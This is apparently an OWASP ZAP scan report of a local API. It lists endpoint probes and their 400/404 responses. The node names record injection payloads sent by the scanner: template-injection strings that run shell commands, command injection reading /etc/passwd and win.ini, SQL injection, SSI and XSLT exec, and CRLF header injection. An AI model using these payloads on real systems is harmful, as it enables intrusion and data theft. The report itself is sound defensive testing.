# ZAP Scanning Report

ZAP by [Checkmarx](https://checkmarx.com/).


## Summary of Alerts

| Risk Level | Number of Alerts |
| --- | --- |
| High | 0 |
| Medium | 0 |
| Low | 1 |
| Informational | 1 |




## Insights

| Level | Reason | Site | Description | Statistic |
| --- | --- | --- | --- | --- |
| Medium | Exceeded High | http://127.0.0.1:8765 | Percentage of responses with status code 4xx | 96 % |
| Low | Warning |  | ZAP errors logged - see the zap.log file for details | 13    |
| Low | Warning |  | ZAP warnings logged - see the zap.log file for details | 1    |
| Info | Informational |  | Percentage of network failures | 1 % |
| Info | Informational | http://127.0.0.1:8765 | Percentage of responses with status code 2xx | 3 % |
| Info | Informational | http://127.0.0.1:8765 | Percentage of endpoints with content type application/json | 99 % |
| Info | Informational | http://127.0.0.1:8765 | Percentage of endpoints with method GET | 12 % |
| Info | Informational | http://127.0.0.1:8765 | Percentage of endpoints with method POST | 87 % |
| Info | Informational | http://127.0.0.1:8765 | Count of total endpoints | 148    |







## Alerts

| Name | Risk Level | Number of Instances |
| --- | --- | --- |
| Unexpected Content-Type was returned | Low | 2 |
| A Client Error response code was returned by the server | Informational | 143 |




## Alert Detail



### [ Unexpected Content-Type was returned ](https://www.zaproxy.org/docs/alerts/100001/)



##### Low (High)

### Description

A Content-Type of text/html was returned by the server.
This is not one of the types expected to be returned by an API.
Raised by the 'Alert on Unexpected Content Types' script

* URL: http://127.0.0.1:8765
  * Node Name: `http://127.0.0.1:8765`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://127.0.0.1:8765/
  * Node Name: `http://127.0.0.1:8765/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``


Instances: 2

### Solution



### Reference




#### Source ID: 4

### [ A Client Error response code was returned by the server ](https://www.zaproxy.org/docs/alerts/100000/)



##### Informational (High)

### Description

A response code of 400 was returned by the server.
This may indicate that the application is failing to handle unexpected input correctly.
Raised by the 'Alert on HTTP Response Code Error' script

* URL: http://127.0.0.1:8765/5821562206598208020
  * Node Name: `http://127.0.0.1:8765/5821562206598208020`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api
  * Node Name: `http://127.0.0.1:8765/api`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/
  * Node Name: `http://127.0.0.1:8765/api/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/4749514463997319188
  * Node Name: `http://127.0.0.1:8765/api/4749514463997319188`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1
  * Node Name: `http://127.0.0.1:8765/api/v1`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/
  * Node Name: `http://127.0.0.1:8765/api/v1/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/6471996973165739377
  * Node Name: `http://127.0.0.1:8765/api/v1/6471996973165739377`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/devices/
  * Node Name: `http://127.0.0.1:8765/api/v1/devices/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/info/
  * Node Name: `http://127.0.0.1:8765/api/v1/info/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/
  * Node Name: `http://127.0.0.1:8765/api/v1/live/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/571113269733195881
  * Node Name: `http://127.0.0.1:8765/api/v1/live/571113269733195881`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/actuator/health
  * Node Name: `http://127.0.0.1:8765/api/v1/live/actuator/health`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/systems/
  * Node Name: `http://127.0.0.1:8765/api/v1/systems/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/start
  * Node Name: `http://127.0.0.1:8765/api/v1/live/start ()({system,release,params:{input,output}})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/start/
  * Node Name: `http://127.0.0.1:8765/api/v1/live/start/ ()({system,release,params:{input,output}})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("3658263613283088861.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("5;URL='https://3658263613283088861.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("5;URL='https://3658263613283088861.owasp.org/?John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()(";")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("<!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("<xsl:value-of select=\"document('http://127.0.0.1:22')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe AND 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe AND 1=2 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe OR 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe&cat /etc/passwd&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe' AND '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe;get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe\" UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe\"&cat /etc/passwd&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe\";cat /etc/passwd;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe\";get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("Set-cookie: Tamper=7d7a39cd-ea5f-4570-829f-d7216cf52d09")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("URL='http://3658263613283088861.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("\"'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("\"+response.write(831,844*545,528)+\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("any?\nSet-cookie: Tamper=7d7a39cd-ea5f-4570-829f-d7216cf52d09")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("any?\r\nSet-cookie: Tamper=7d7a39cd-ea5f-4570-829f-d7216cf52d09")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("any?\r\nSet-cookie: Tamper=7d7a39cd-ea5f-4570-829f-d7216cf52d09\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("any\nSet-cookie: Tamper=7d7a39cd-ea5f-4570-829f-d7216cf52d09")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("any\r\nSet-cookie: Tamper=7d7a39cd-ea5f-4570-829f-d7216cf52d09")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("any\r\nSet-cookie: Tamper=7d7a39cd-ea5f-4570-829f-d7216cf52d09\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("fdUZUtBhaiFGNADQnGiRYkgWgQdWlrcGvhAwgwITArZpSTwkKIysArthOpVASPACjjKhZtBOwWvZduoFEvCbQQLbITxRrtRrKyoaraqIjckKaBFIquSgvQXaUxbCagWVoCqjIAPdRPyXsVxFIusKrtJGUqprYlbOZOEwxRWDQaHvnmAljLQXepcLmkIKQwptOmswSXlxeSjechWhaLjlSMfsJgPhTAcuEoulkZavYLpWUIWuAShHVykhRuMyLDRdXQZYOsVpyLJSgqdvCKWxMlZlsAkNLSaqPhQUJCdkdpTMMRYfpXcNOmJHUvaHZoGdNGmIIXfRIhicTkgNOiTgDtKVlcQPXTPxqxQkatvMgELmwrmuFHQlhvFBubpSXRxOXlvCmZtEfRhAVUghShCsCZPyjHVkpYABbalpoodwcYqaCnTkoXYVoAXcpXCtxGVbuByIGZyWaeYcXkGOcwnxiOmoaJgGsSNkZgeyfDyxfgtSeoUUIhIlQqLmtkUHKSt)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("http://\\3658263613283088861.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
